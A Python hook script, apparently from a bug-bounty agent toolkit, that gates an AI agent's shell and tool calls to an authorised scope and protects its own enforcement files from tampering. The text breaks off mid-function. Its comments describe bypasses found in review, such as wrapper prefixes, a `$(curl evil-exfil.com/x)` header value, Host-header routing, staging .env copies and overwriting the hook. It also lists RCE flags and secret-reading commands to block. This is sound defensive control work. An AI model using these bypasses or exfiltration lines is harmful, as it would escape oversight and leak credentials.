#!/usr/bin/env python3
"""Claude Code PreToolUse hook: make the scope gate structurally unskippable.

Today, scope compliance depends on each agent's system-prompt instruction to
run scripts/check-scope.sh before a Tier-2 action -- an LLM could in
principle skip that step. This hook runs the same scope_guard.py check
outside the model's control, before the tool call is allowed to execute at
all (Phase 2.8 backlog item, ARCHITECTURE.md).

Claude Code feeds {"tool_name": ..., "tool_input": {...}} on stdin before
every tool call. Exit 2 blocks the call and surfaces stderr to the agent as
the reason; exit 0 allows it.

Deliberately narrow scope, so ordinary repo development (git, go install,
pip install, editing files, curl-ing a package registry) never trips this:

- Bash commands only trigger a check when the invoked binary is one of the
  actual Tier-2 tools HuntMCP's own MCP servers shell out to (see
  mcp-servers/*/server.py's run_tool() calls), plus curl/wget -- not any
  command that merely contains a domain-looking string. curl/wget are
  included even though no dedicated MCP server wraps them, because they are
  the most direct unguarded path to a live target -- a raw `curl
  https://target.com/...` was previously invisible to this hook entirely.
- MCP tool calls only trigger a check for the Tier-2 (target-touching)
  servers -- writeup-mcp/memory-mcp/lessons-mcp/chainer-mcp operate on local
  knowledge, not a live target, and are exempt.
- WebFetch/webfetch (both harnesses' native URL-fetch tool) is
  deliberately NOT scope-gated at all, unlike Bash's curl/wget --
  briefly was (2026-08-29), then reverted the same day. curl/wget send
  attacker-controlled requests AT a target (probing, exploiting);
  WebFetch's actual use in this agent system is overwhelmingly read-only
  research (a CVE page, a writeup, vendor docs) that never touches the
  target at all, and gating it the same way as curl blocked that
  entirely -- any research URL that wasn't the target itself or on the
  dev-infra allowlist got refused as "not in scope," which isn't a
  meaningful authorization boundary for reading a public webpage the way
  it is for sending a crafted request to a target's own infrastructure.
- example.com/example.org/example.net/localhost/loopback hosts are always
  allowed with no engagement.yaml required -- that's normal
  development/testing, not a live engagement. A small allowlist of known
  dev infrastructure (GitHub, PyPI, npm, Go module proxy, Debian/Ubuntu
  package mirrors -- scope_guard.py's DEV_INFRA_HOSTS) is allowed ONLY for a
  Bash command whose every Tier-2 binary is plain curl/wget (a download), not
  for scanners or Tier-2 MCP tools. RFC1918/link-local/metadata IPs are NOT
  exempt (2026-11-22 scope-bypass fix): list a lab range in in_scope
  explicitly, e.g. "10.88.0.*".
"""

from __future__ import annotations

import fnmatch
import glob
import ipaddress
import json
import os
import re
import shlex
import socket
import sys
import tarfile
import tempfile
import zipfile
from pathlib import Path
from urllib.parse import urlsplit

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "mcp-servers"))
from audit_log import log_call as _log_call  # noqa: E402
import hook_confirm  # noqa: E402
import rce_confirm  # noqa: E402
import engagement_paths  # noqa: E402
import ui_walk_grant  # noqa: E402
import state_change_confirm  # noqa: E402
from scope_guard import NoEngagementFile, is_in_scope, load_engagement  # noqa: E402
from scope_guard import _normalize_host  # noqa: E402
from scope_guard import is_dev_infra_host as _is_dev_infra_host  # noqa: E402
from scope_guard import is_passive_third_party_host as _is_passive_third_party_host  # noqa: E402
from scope_guard import is_safe_test_host as _is_safe_test_host  # noqa: E402
from scope_guard import looks_like_filename as _looks_like_filename  # noqa: E402

# S6 (Phase-S Tier-2, hook tamper-resistance): the repo root this hook's own
# path and every protected-path entry below is anchored to -- NOT the
# caller's cwd (same rationale as engagement_paths.py's own _REPO_ROOT: a
# relative Bash-write target must resolve consistently regardless of what
# directory the agent happened to be in when it ran the command).
_REPO_ROOT = Path(__file__).resolve().parents[2]

# The exact binaries HuntMCP's MCP servers shell out to (mcp-servers/*/server.py
# run_tool() calls) -- the real Tier-2 boundary, not a guess. curl/wget are
# added separately below: unlike the others, they're not wrapped by any
# dedicated MCP server today, so a raw `curl https://target.com/...` was a
# genuine unguarded path to a live target, not just a defense-in-depth
# duplicate of an MCP wrapper. Found 2026-08-26 while reviewing an external
# skill library (uphiago/recon-skills) whose procedures are curl-heavy --
# adopting that style of content without this fix would have made scope
# enforcement bypassable by construction.
TIER2_BASH_TOOLS = {
    "subfinder", "httpx", "katana", "nmap", "nuclei", "sqlmap", "dalfox", "ffuf",
    "curl", "wget",
    # scripts/curl-rl.sh is a drop-in curl wrapper (adds reactive 429/
    # Retry-After backoff a PreToolUse hook has no way to provide itself --
    # a hook can only allow/block a command before it runs, it can't wrap
    # or retry the actual subprocess execution). Listed here explicitly so
    # calling it instead of raw curl is not a way to silently skip scope
    # enforcement just because the binary name changed.
    "curl-rl.sh",
}

# curl/wget also legitimately touch non-target infrastructure during ordinary
# MCP-server development -- package registries, source hosting, docs. That
# allowlist (DEV_INFRA_HOSTS) lives in scope_guard.py (is_dev_infra_host) and
# is exempt ONLY for a download-only Bash command (see _is_candidate_exempt).
# It is deliberately NOT part of is_safe_test_host any more: that made
# github.com etc. scannable by every Tier-2 tool (2026-11-22 bypass fix).
# Kept separate from content_scanner.py's KNOWN_GOOD_HOSTS (that allowlist is
# for outbound calls made BY this repo's own Python code to known service
# integrations; this one is for a human/agent curl-ing the open internet
# during development -- different concern, deliberately not shared).

# MCP servers that actually touch a live target vs. operate on local knowledge only.
TIER2_MCP_SERVERS = {
    "subfinder-mcp", "httpx-mcp", "katana-mcp", "nmap-mcp",
    "nuclei-mcp", "sqlmap-mcp", "dalfox-mcp", "ffuf-mcp", "watch-mcp",
    "waf-bypass-mcp", "browser-mcp", "playwright-mcp", "idor-mcp",
    # schemathesis-mcp's run_schema_test(url, target) sends real HTTP
    # requests to `target` (and fetches `url` itself) -- both HOST_ARG_KEYS
    # entries, caught automatically. The server also enforces this in-code
    # via scope_guard.outbound_policy_error()+is_in_scope() before ever
    # calling job_runtime.start_job (see mcp-servers/schemathesis-mcp/
    # server.py's own _scope_or_error) -- this hook entry is the early
    # filter, not the only boundary, same relationship as idor-mcp's.
    "schemathesis-mcp",
    # obscura-mcp is the same live-target-touching browser-automation role
    # as browser-mcp/playwright-mcp above -- added here so it gets the
    # identical structural scope-gate, not just the documented-convention
    # one. NOTE (corrected after initially overclaiming this): only
    # browser_navigate(url) actually carries a HOST_ARG_KEYS-matching
    # param, per obscura's real MCP tool schema -- browser_screenshot/
    # browser_evaluate/browser_click/etc. act on the already-navigated
    # page's current state and take no url, so they aren't independently
    # re-gated. This isn't a live bypass today (there's no host to check
    # on those calls), but it does mean scope enforcement for an obscura
    # session lives entirely at its one browser_navigate call -- an
    # in-page redirect or a followed link that lands somewhere out of
    # scope is not itself re-checked. connect-obscura.sh's own printed
    # instructions tell agents to always browser_navigate to the exact
    # intended URL rather than relying on in-page navigation.
    "obscura-mcp",
    # ad-recon-mcp's kerberoast_tool/asreproast_tool both take a `domain`
    # param (an AD domain, e.g. "corp.local") -- unlike aws/azure/
    # gcp-postexploit-mcp (which take a credential, not a domain, and are
    # deliberately NOT here -- see their own module docstrings), this one
    # genuinely has a hostname-shaped arg HOST_ARG_KEYS can extract and
    # check, so it gets the same real scope-gate every other domain-taking
    # Tier-2 server already does.
    "ad-recon-mcp",
    # ws-rpc-mcp's call_ddp_method(url, ...) sends a real WebSocket
    # connection + method call to the live target, same live-target-
    # touching role as idor-mcp -- registered whole-server (not the
    # MIXED/TIER2_MCP_TOOLS per-tool pattern case-mcp uses) since this is
    # this server's PRIMARY purpose, not a named subset of it. Its other
    # tool, enumerate_ddp_methods(js_file_path), takes no HOST_ARG_KEYS-
    # matching arg (reads an already-downloaded local file, same contract
    # as secrets-mcp's scan_directory()/extract_endpoints()) -- whole-
    # server registration doesn't force a scope check onto it: this
    # hook's own host-extraction finds no candidates on that call and
    # passes it through untouched, identical to how idor-mcp's own
    # whole-server registration never gated a hypothetical local-only
    # tool on that server either.
    "ws-rpc-mcp",
    # discspec-mcp's discover_from_openapi(url)/discover_from_graphql(url)
    # both fetch real content from the live target (the spec itself, or a
    # POSTed introspection query) via http_probe.fetch() -- same
    # live-target-touching role as idor-mcp/schemathesis-mcp. The
    # server's own in-code _resolve_engagement()/_scope_or_error() check
    # (mirroring schemathesis-mcp's identical pattern) is the real,
    # definitive scope boundary; this hook entry is the early filter on
    # top of it, same relationship as schemathesis-mcp's own entry above.
    "discspec-mcp",
}

# MIXED MCP servers: mostly local (bookkeeping / DB reads), but a NAMED subset
# of their tools touches a live target. Listing a server here instead of in
# TIER2_MCP_SERVERS means: "scope-gate ONLY these exact tool names on this
# server; treat every other tool on it as local and never scope-check it."
# Without this, a `target`/`url`-shaped arg on a purely local tool (e.g.
# case-mcp's log_experiment(target=...) / check_experiment_exists(target=...),
# which only write/read a SQLite row) would be mistaken for a network
# destination and blocked. A future mixed server adds one entry here; the
# whole-server TIER2_MCP_SERVERS path is unchanged for every server on it.
#
# IMPORTANT -- for case-mcp's two CEM senders this hook's host extraction
# from their `url` arg is only a cheap EARLY FILTER, not the security
# boundary. The URL cem_engine.run_intervention actually fetches is
# meta["base_request"]["url"], which is stored engagement state this hook
# cannot see without coupling to the CEM schema. The DEFINITIVE, decoupling-
# proof scope check for those sends lives in mcp-servers/case-mcp/server.py
# (_scope_or_error, reusing scope_guard) and runs before run_intervention.
#
# fetch_with_provenance (C1a: curl/tool_resolver wire-provenance source --
# real request + case_store evidence in one call, replacing an agent's
# raw Bash curl for anything that needs to be a finding's evidence) has
# NO such indirection: its own `url` arg IS the exact URL it fetches, so
# this hook's check on it is a real pre-check, not just an early-filter
# label -- same belt-and-suspenders relationship to its own in-code
# _fetch_scope_or_error() (reusing scope_guard, same as the two senders
# above) as every whole-server TIER2_MCP_SERVERS entry already has.
TIER2_MCP_TOOLS: dict[str, frozenset[str]] = {
    "case-mcp": frozenset({"determinism_gate", "run_counterfactual", "fetch_with_provenance",
                           "run_cem_pipeline"}),
}

# The reverse of TIER2_MCP_TOOLS: tools on a whole-server TIER2_MCP_SERVERS
# entry that only read/write local state, so their `target` arg is a DB key,
# not a destination. Listed by exact name so any NEW tool on the server stays
# gated by default. watch-mcp's stop_watch()/get_watch_history() are one
# SQLite UPDATE/SELECT each (mcp-servers/watch-mcp/server.py) -- gating them
# meant a watch on a previous engagement's domain could not even be paused
# after switching engagements.
TIER2_LOCAL_ONLY_TOOLS: dict[str, frozenset[str]] = {
    "watch-mcp": frozenset({"stop_watch", "get_watch_history"}),
}

HOST_ARG_KEYS = ("domains", "domain", "target", "targets", "url", "host", "hosts")

HOSTNAME_RE = re.compile(
    r"\b(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}\b"
)

URL_RE = re.compile(r"https?://[^\s\"'<>]+")

# Matches a whole email address (local-part@domain), so it can be blanked
# out of a command BEFORE the HOSTNAME_RE fallback scan runs -- reported
# live, independently, across two engagements: a curl call whose JSON
# request body or header value contained a free-text email address was
# blocked as "host not in scope" even though the actual request target
# (matched separately, via URL_RE, before this fallback regex ever runs)
# was fully in scope. An email domain is data being sent IN a request, not
# a destination the request is being sent TO -- it was never a real scope
# violation to begin with, so this loses no genuine detection.
#
# Deliberately a whole-span removal (same pattern as URL_RE's span removal
# below), NOT a bare `(?<!@)` lookbehind on HOSTNAME_RE itself -- a
# lookbehind only blocks a match from STARTING immediately after "@", but
# HOSTNAME_RE's own label pattern allows hyphens inside a label, so for a
# hyphenated domain (e.g. "tester@my-mail-host.example.org") the regex
# engine can still re-enter and match a bogus PARTIAL suffix like
# "mail-host.example.org" starting right after the hyphen -- confirmed by
# hand: `(?<!@)`-only left "corp.com" leaking out of
# "tester@realtarget-corp.com". Removing the whole matched email span
# first closes that; there's no substring left for HOSTNAME_RE to
# re-enter on.
# NOTE (2026-11-22): no longer applied to commands -- blanking every email span
# also erased real `user@host` destinations. Request-data emails are now
# skipped via _CURL_DATA_FLAGS instead; kept only as the documented pattern.
EMAIL_RE = re.compile(
    r"[A-Za-z0-9._%+-]+@(?:[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?\.)+[A-Za-z]{2,}"
)

# Matches a quoted -H/--header flag's whole argument value, so it can be
# blanked out of a command BEFORE any URL/hostname extraction runs, same
# whole-span-removal pattern as EMAIL_RE above and for the same underlying
# reason: a header VALUE is data being SENT in a request, not a destination
# the request is being sent TO. _ATTACKER_PLACEHOLDER_HOSTS below already
# covered this for three hardcoded PoC placeholder names (evil.com/
# attacker.com/malicious.com in an `Origin:`/`Referer:` header), but a
# genuine, real-looking domain in a header value -- e.g. a Host-header-
# injection test's `-H "X-Forwarded-Host: internal.example.org"`, or any
# other header whose value happens to be domain- or URL-shaped -- was still
# flagged as a second host requiring its own in_scope entry, reported live
# across engagement retrospectives. Applied BEFORE URL_RE runs (not after,
# unlike EMAIL_RE) because a header value can itself be a full URL (e.g.
# `-H "Referer: https://otherdomain.com/page"`), which URL_RE would
# otherwise match directly as if it were the request's real target.
# Deliberately only the QUOTED form (`-H "..."` / `-H '...'` /
# `--header "..."`); curl/wget header values containing a `:` essentially
# always need quoting to survive shell word-splitting, so this covers the
# realistic case. ACKNOWLEDGED, NOT FIXED: an unquoted header value with no
# spaces (`-H X-Custom:val`) is not matched -- same "cheap regex scan, not
# a full shell parser" honesty as this file's other documented limits.
HEADER_VALUE_RE = re.compile(r"(?:-H|--header)\s+(['\"])(.*?)\1", re.DOTALL)

# Code-review findings #1/#2 (CONFIRMED via direct reproduction): the
# blanket "blank the whole header-value span" rule above has two bypasses
# of its own, both closed in _blank_header_value_unless_exempt() below
# rather than here, since both need to inspect the matched VALUE itself:
#
# #1 command substitution: a header value isn't always inert data being
# sent -- `-H "X-Forwarded-Host: $(curl evil-exfil.com/x)"` embeds a REAL
# network call inside what looks like a header value, and blanking the
# whole span hid that call from URL_RE/HOSTNAME_RE entirely, with no
# audit entry. A value containing `$(` must stay exposed to normal
# extraction instead of being blanked.
#
# #2 Host-header vhost routing: unlike every other header, `Host:`'s
# value IS the effective request destination for a vhost-routed backend
# -- `curl https://allowed-corp.com -H "Host: internal-admin.example.org"`
# connects to allowed-corp.com's IP but the backend routes the request to
# internal-admin.example.org's vhost. Blanking it let a command target an
# unauthorized vhost merely by putting it in a Host header instead of the
# URL. Carved out of the blanket exemption by name, not by shape, since a
# Host header's value is normally a bare hostname indistinguishable in
# shape from any other header's value.
_HOST_HEADER_NAME_RE = re.compile(r"^\s*host\s*:", re.IGNORECASE)


def _blank_header_value_unless_exempt(m: re.Match) -> str:
    value = m.group(2)
    if _HOST_HEADER_NAME_RE.match(value) or "$(" in value:
        return m.group(0)
    return " "

# SAFE_TEST_HOSTS/DEV_INFRA_HOSTS/NON_TLD_FILE_EXTENSIONS and the
# is_safe_test_host() check itself moved to scope_guard.py 2026-08-29 -- it's
# the shared authority scripts/check-scope.sh's CLI also needs (that script
# used to have NO such exemption at all, so an agent following its own
# "run check-scope.sh before touching any host" instruction would self-block
# on example.com/github.com the moment any unrelated engagement.yaml
# existed, something this hook itself never actually required). Imported
# as _is_safe_test_host above.

# Deliberately kept local, NOT part of scope_guard.is_safe_test_host(): these
# are for filtering candidates out of this hook's own blanket command-text
# regex scan specifically, not for deciding whether a host is authorized.
# `curl ... -H "Origin: https://evil.com"` has evil.com as a header VALUE,
# not the host actually being contacted -- but if evil.com were ever the
# actual target argument to a real Tier-2 tool, it still needs a genuine
# in_scope entry like any other domain (someone could really own it).
_ATTACKER_PLACEHOLDER_HOSTS = {"evil.com", "attacker.com", "malicious.com"}


def _is_candidate_exempt(host: str, *, download_only: bool = False) -> bool:
    """Whether an extracted candidate needs no scope check. `download_only`
    is True only for a Bash command whose every Tier-2 binary is a plain
    curl/wget-style fetcher -- then (and only then) DEV_INFRA_HOSTS
    (github.com, pypi.org, ...) are exempt, so fetching a package still works
    but pointing a scanner at github.com does not (2026-11-22 bypass fix;
    dev infra used to be exempt for every Tier-2 tool via is_safe_test_host)."""
    return (_is_safe_test_host(host)
            or _looks_like_filename(host)
            or _normalize_host(host) in _ATTACKER_PLACEHOLDER_HOSTS
            or (download_only and (_is_dev_infra_host(host) or _is_passive_third_party_host(host))))


def _first_word(command: str) -> str:
    stripped = command.strip()
    return stripped.split()[0].rsplit("/", 1)[-1] if stripped else ""


# Splits a bash command on the shell operators that start a new sub-command
# (chaining, piping, subshells, newlines) so a blocked command can't be
# smuggled in as the second half of `curl ... && rm -rf data/`. Deliberately
# NOT a blanket `\brm\b` substring scan -- that would also flag an unrelated
# file literally named `rm.log` in a redirect. Matching Bash(rm *)/Bash(rm)
# prefix semantics per sub-command is the same rule .claude/settings.json
# already enforces, just extended across `;`/`&&`/`|`/`$(`.
#
# Deliberately excludes a bare `)` as a split point -- regex can't balance
# parens, so treating every `)` as "end of a $(...) subshell" would also
# split on a stray `)` from unrelated command text (e.g. a Python literal
# passed via `python3 -c "..."`), putting whatever text follows it into its
# own piece and false-positive-blocking on an unrelated "rm" that appears
# later in the same command line, not at a real sub-command boundary.
#
# Also deliberately excludes a bare backtick -- confirmed live 2026-08-26:
# writing a PR body via `gh pr create --body "$(cat <<'EOF' ... EOF)"` with
# markdown inline code like `` `rm -f scratch-file.txt` `` in the body text
# tripped this exact check, because a lone backtick was treated as opening a
# command substitution and everything after it (starting with "rm") became
# its own piece. Backtick substitution is legacy syntax modern agents rarely
# use for real chaining, and this codebase writes a lot of markdown-heavy
# commit/PR-body text through Bash -- the false-positive cost of keeping it
# outweighs the real-smuggling coverage it would add on top of `$(`.
_CHAIN_SPLIT_RE = re.compile(r"&&|\|\||[;&|\n]|\$\(")
# Separators only (no `$(`): used where a substitution must stay attached to
# the command whose argument it is (_engagement_plant_hit).
_PLANT_SPLIT_RE = re.compile(r"&&|\|\||[;&|\n]")


# Shared by _is_rm_command()/_reads_env_file()/_is_persistent_rce_command()/
# _writes_protected_path() -- all need "the real invoked binary, past any
# wrapper" as their first word, and used to each re-derive this
# independently (found in code review: two copies of the same
# security-relevant matching rule that could silently drift).
#
# S-GATE adversarial-regression finding (CONFIRMED, 4 independent
# verification passes, 9/10 confidence each): this only ever recognized
# "sudo"/"env" as strippable -- any OTHER leading wrapper (`timeout N`,
# `nice`, `nohup`, `stdbuf -oFLAG`, `ionice`, `chrt`, `taskset`, `setsid`)
# left the real command in second-or-later position, silently defeating
# every check built on top of this (the rm-block, the .env-block, and
# especially _writes_protected_path()'s S6 hook-tamper-resistance check --
# live-reproduced: `timeout 5 cp /tmp/x scripts/hooks/scope_gate_hook.py`
# was ALLOWED with zero confirm prompt). `_is_persistent_rce_command()`
# happened to survive this specific bug class only because IT ALSO scans
# every word's basename rather than relying on this function's positional
# result -- that workaround was never applied here, where several callers
# genuinely need the correct first-word position (e.g. _writes_protected_
# path()'s per-command destination-argument parsing).
#
# `timeout` is handled specially: unlike the others, its own next
# positional argument is a duration, not the real command, so both words
# must be dropped (`timeout 30 cp ...` -> `cp ...`, not `30 cp ...`).
#
# ACKNOWLEDGED, NOT FIXED (same "cheap word scan, not a full shell parser"
# honesty as this file's other documented limits): a wrapper whose own
# flag takes a SEPARATE, space-delimited value (`nice -n 10 cp ...`,
# `chrt -f 50 cp ...`, `taskset -c 0 cp ...`, `timeout -s KILL 5 cp ...`,
# `timeout -k 10 5 cp ...`) is not fully unwrapped -- only an ATTACHED
# flag (`stdbuf -o0 cp ...`, `timeout --signal=KILL 5 cp ...`) or a bare
# wrapper with no flags at all is. Closing that fully would mean
# hardcoding each wrapper's own flag-arity grammar. See
# test_hook_tamper_resistance.py's own explicit regression tests
# asserting these specific remaining cases are NOT caught.
#
# S-GATE round-2 adversarial-regression finding (CONFIRMED live, High
# severity, FIXED): an EARLIER version of the `timeout` branch below
# didn't skip `timeout`'s own leading flags at all before checking for the
# duration -- `timeout --signal=KILL 5 cp ...` (an ordinary, realistic
# invocation, no exotic shell tricks) left `--signal=KILL` itself in
# first-word position, silently swallowing `cp` into an unchecked
# position -- worse than not stripping `timeout` at all, since it
# defeated the rm-block/.env-block/hook-tamper-resistance checks
# simultaneously. Fixed by skipping leading attached-form flags first.
_BARE_PREFIX_WRAPPERS = ("sudo", "env", "nice", "nohup", "setsid", "ionice", "chrt", "taskset", "stdbuf")


def _strip_prefix_words(words: list[str]) -> list[str]:
    while len(words) > 1:
        head = words[0].rsplit("/", 1)[-1]
        if head == "timeout":
            words = words[1:]
            # S-GATE round-2 adversarial-regression finding (CONFIRMED
            # live, High severity): a real GNU `timeout` flag placed
            # BEFORE the duration (`timeout --signal=KILL 5 cp ...`) used
            # to make this stop immediately (the next word was a flag, not
            # a bare duration), leaving the FLAG ITSELF in first-word
            # position -- silently swallowing the real command into a
            # position nothing checks, worse than not stripping at all.
            # Skip every leading ATTACHED-form flag (`--signal=KILL`,
            # `--foreground`) before checking for the duration positional.
            while len(words) > 1 and words[0].startswith("-"):
                words = words[1:]
            if len(words) > 1 and not words[0].startswith("-"):
                words = words[1:]  # timeout's own duration positional, not the real command
            continue
        if head in _BARE_PREFIX_WRAPPERS:
            words = words[1:]
            # Skip any of the wrapper's OWN attached-form flags
            # (`stdbuf -o0 cmd`) so the loop lands on the real command --
            # a SEPARATE, space-delimited flag value (`nice -n 10 cmd`) is
            # the documented, not-fully-handled case above.
            while len(words) > 1 and words[0].startswith("-"):
                words = words[1:]
            continue
        break
    return words


def _is_rm_command(command: str) -> bool:
    for piece in _CHAIN_SPLIT_RE.split(command):
        words = _strip_prefix_words(piece.split())
        if not words:
            continue
        if words[0].rsplit("/", 1)[-1] == "rm":
            return True
    return False


# S3 (secrets scoped out of untrusted execution): there is no legitimate
# reason an agent's own Bash tool call ever needs to read .env's raw
# contents -- every real consumer reads a credential via
# dotenv_loader.get_secret() inside a trusted MCP server process, never
# via a shell command. Same blanket "never run, never ask" category as
# the rm-block above, independent of scope/engagement state.
#
# Gated on the SUB-COMMAND'S OWN FIRST WORD being one of these read/
# interpreter-shaped binaries, same precedent as _is_rm_command() only
# checking the first word of each piece -- not a scan of every word
# anywhere in the command. Necessary, found live: _CHAIN_SPLIT_RE splits
# on newlines too (so a real multi-line shell script's separate commands
# are each checked independently, same as rm's), but that also means a
# heredoc's own multi-line TEXT BODY (e.g. `git commit -m "$(cat <<'EOF'
# ...prose mentioning the word .env...  EOF)"`) gets torn into one
# "piece" per line of prose -- scanning every word of a prose line for a
# bare ".env" token false-positive-blocks on ordinary documentation text
# that merely mentions the filename, not an actual read of it. Requiring
# the line's own first word to already be a recognized read command
# closes that: a commit-message prose line's first word is essentially
# never "cat"/"grep"/"python3"/etc.
_ENV_FILE_READ_COMMANDS = {
    "cat", "head", "tail", "less", "more", "grep", "egrep", "fgrep",
    "awk", "sed", "strings", "xxd", "hexdump", "od",
    "vim", "vi", "nano", "emacs", "bat",
    "python3", "python", "node", "perl", "ruby", "php",
    # Copy/transfer/archive commands -- staging exfiltration (`cp .env
    # /tmp/x`) doesn't itself print contents into the agent's visible
    # transcript the way `cat` does, but it's the same "get .env's
    # contents somewhere retrievable" move, one step removed. Found live
    # in code review: `cp .env /tmp/x && cat /tmp/x` bypassed the block
    # entirely -- neither half individually named `.env` as a read target.
    "cp", "mv", "rsync", "tar", "cpio", "scp", "install", "dd", "base64",
}


def _reads_env_file(command: str) -> bool:
    for piece in _CHAIN_SPLIT_RE.split(command):
        try:
            words = shlex.split(piece)
        except ValueError:
            words = piece.split()
        words = _strip_prefix_words(words)
        if not words:
            continue
        first = words[0].rsplit("/", 1)[-1]
        if first not in _ENV_FILE_READ_COMMANDS:
            continue
        for word in words[1:]:
            # .rstrip(")") handles $(cat .env)'s unclosed-by-this-regex
            # trailing paren (found live in code review): _CHAIN_SPLIT_RE
            # splits on the opening "$(" but can't balance the matching
            # close (same documented regex limitation as the rm-block's
            # own bare-')' exclusion), so the argument word is ".env)"
            # rather than ".env" -- strip it before comparing.
            if word.rsplit("/", 1)[-1].rstrip(")") == ".env":
                return True
    return False


# S4 (persistent-RCE / state-changing confirmation tier): sqlmap's own
# --os-shell/--os-pwn/--os-cmd/--os-bof flags escalate a confirmed SQLi
# finding into actual OS-level command execution on the target -- a much
# bigger step than the read-only injection testing every other sqlmap flag
# performs, and until now nothing distinguished it from an ordinary sqlmap
# call. Blanket "never run without an explicit human confirm on file" rule,
# same category as the rm-block and .env-block above (independent of
# scope/engagement state -- being in-scope doesn't itself authorize this).
# See mcp-servers/rce_confirm.py's own module docstring for why the "ask"
# side of this has to be a separate, human-run interactive script rather
# than a declarative bash permission (same reason as the rm-block's own
# comment above: a static declarative "ask"/deny permission can't inspect
# the actual command, so enforcement has to be this hook).
_PERSISTENT_RCE_FLAGS = {"--os-shell", "--os-pwn", "--os-cmd", "--os-bof"}


def _is_persistent_rce_command(command: str) -> bool:
    if "sqlmap" not in command:
        # Cheap short-circuit before any parsing -- this runs on every
        # single Bash call (git status, file edits reaching Bash, ...),
        # and the overwhelming majority never mention sqlmap at all.
        return False
    for piece in _CHAIN_SPLIT_RE.split(command):
        try:
            words = shlex.split(piece)
        except ValueError:
            words = piece.split()
        words = _strip_prefix_words(words)
        if not words:
            continue
        # Regression (code-review finding, CONFIRMED, found by 2
        # independent review angles): checking only words[0] missed any
        # wrapper that puts other words first -- `timeout 600 sqlmap -u x
        # --os-shell` or `xargs -I{} sqlmap {} --os-shell` both evaded
        # detection entirely, since "sqlmap" was never in first-word
        # position. Scan every word in the piece for "sqlmap" (as its own
        # basename-stripped token, not a substring of some other word) and
        # for a persistent-RCE flag, and require both to co-occur in the
        # SAME piece -- this still won't parse an opaque nested command
        # string (`bash -c "sqlmap ... --os-shell"`, a python3 -c
        # subprocess call), the same acknowledged gap the rm-block and
        # .env-block already carry for the identical reason (see this
        # file's own module docstring): closing that would mean actually
        # parsing arbitrary shell/interpreter syntax, not a cheap
        # word-scan.
        basenames = [w.rsplit("/", 1)[-1] for w in words]
        if "sqlmap" not in basenames:
            continue
        for word in words:
            # sqlmap accepts both "--os-cmd whoami" and "--os-cmd=whoami" --
            # match on the flag prefix before any "=", not exact equality,
            # or the "=" form would silently slip through.
            flag = word.split("=", 1)[0]
            if flag in _PERSISTENT_RCE_FLAGS:
                return True
    return False


# S6 (hook tamper-resistance): the files that constitute the scope-gate
# enforcement boundary itself -- scope_gate_hook.py, every module it
# imports to do real enforcement (scope/audit/RCE-confirm/sandbox/
# secrets), the Claude Code hook registration (.claude/settings.json), the
# MCP server registration (.mcp.json -- which servers load, a tamper
# vector of its own), .claude/settings.local.json (gitignored but still
# carries permission allows / the disabled-MCP-servers list), and both
# confirm scripts. *Why this file exists at all*: without this, an agent
# with ordinary Edit/Write/Bash access could simply overwrite
# scope_gate_hook.py (or drop its registration) to silently neutralize
# every S1-S5 control mid-session -- see MASTER-ROADMAP-FINAL-v3.md's
# Phase-S Tier-2 spec ("hook neutralizable mid-session").
_PROTECTED_RELATIVE_PATHS = (
    "scripts/hooks/scope_gate_hook.py",
    "mcp-servers/scope_guard.py",
    "mcp-servers/audit_log.py",
    "mcp-servers/rce_confirm.py",
    "mcp-servers/sandbox_runner.py",
    "mcp-servers/dotenv_loader.py",
    "mcp-servers/hook_confirm.py",
    "mcp-servers/state_change_confirm.py",
    ".claude/settings.json",
    ".claude/settings.local.json",
    ".mcp.json",
    "scripts/confirm-os-shell.sh",
    "scripts/confirm-hook-edit.sh",
    "scripts/confirm-state-change.sh",
    # writes the human-only state_change grant (2026-12-03)
    "scripts/grant-state-change.sh",
    # #164: decides how the human-only UI-walk Pass-2 grant file is parsed --
    # an agent editing it could make load_grant() always return a grant.
    "mcp-servers/ui_walk_grant.py",
    # #163 Q3: every other repo file a registered hook EXECUTES. Editing one
    # runs the editor's code inside this gate (engagement_paths decides which
    # engagement.yaml is the scope; file_lock/redact run on every call) or
    # inside the PostToolUse trace hook, whose own file writes this gate
    # never sees. tests/test_hook_tamper_resistance.py derives this set from
    # the real hook processes and fails if a new import is left out.
    # data/.active-engagement stays unprotected on purpose (switching
    # engagements is normal hunting); its content is validated instead.
    "mcp-servers/engagement_paths.py",
    "mcp-servers/file_lock.py",
    "mcp-servers/redact.py",
    "scripts/hooks/flow_trace_hook.py",
    "mcp-servers/flow_trace.py",
    # #247: the UserPromptSubmit reminder hook. Self-contained on purpose: it
    # imports only engagement_paths + flow_trace (already protected), so the
    # ledger modules it summarizes stay freely editable.
    "scripts/hooks/runbook_hook.py",
    # B3: the trace hook also runs the canary ledger's tool-output scan
    # (case_store is deliberately NOT imported on that path).
    "mcp-servers/canary_ledger.py",
)


def _resolve_maybe_relative(raw: str) -> Path | None:
    # A relative path is anchored to _REPO_ROOT, not the hook process's own
    # cwd -- deterministic and testable, matching every other path-free
    # check in this file. HONEST LIMIT: if an agent has `cd`'d elsewhere
    # and a real Bash command's relative path would actually resolve
    # against that different cwd, this can miss it (or, far less
    # dangerously, over-match) -- the overwhelmingly common case (repo-root
    # cwd, or an absolute path, which is what Edit/Write/NotebookEdit's own
    # tool schemas require) is unaffected.
    # 2026-12-03: when the hook payload carries the shell's real `cwd` (Claude
    # Code keeps it between Bash calls), relative paths resolve against THAT,
    # which closes the limit above for the common `cd` case.
    try:
        p = Path(raw)
        if not p.is_absolute():
            p = Path(_PAYLOAD_CWD or _REPO_ROOT) / p
        return p.resolve()
    except (OSError, ValueError, RuntimeError):
        return None


def _protected_paths() -> frozenset[Path]:
    # Recomputed on every call, not cached at import time: the two confirm-
    # token paths (rce_confirm's os-shell-confirm.json, hook_confirm's own
    # hook-edit-confirm.json) depend on an env override or the currently
    # active engagement, either of which can change between hook
    # invocations. Including them closes the exact gap rce_confirm.py's own
    # module docstring names as an unclosed S4 limit: "an agent with
    # Write/Edit access can fabricate a valid-looking token at the exact
    # path this module resolves to and skip request_confirmation()
    # entirely" -- now that path is itself protected by this same check.
    paths = {_resolve_maybe_relative(rel) for rel in _PROTECTED_RELATIVE_PATHS}
    paths.add(Path(rce_confirm._token_path()).resolve())
    paths.add(Path(hook_confirm._token_path()).resolve())
    # #164: the human-owned Pass-2 grant for the ACTIVE engagement -- if an
    # agent could write it, it could grant itself real canary submits.
    try:
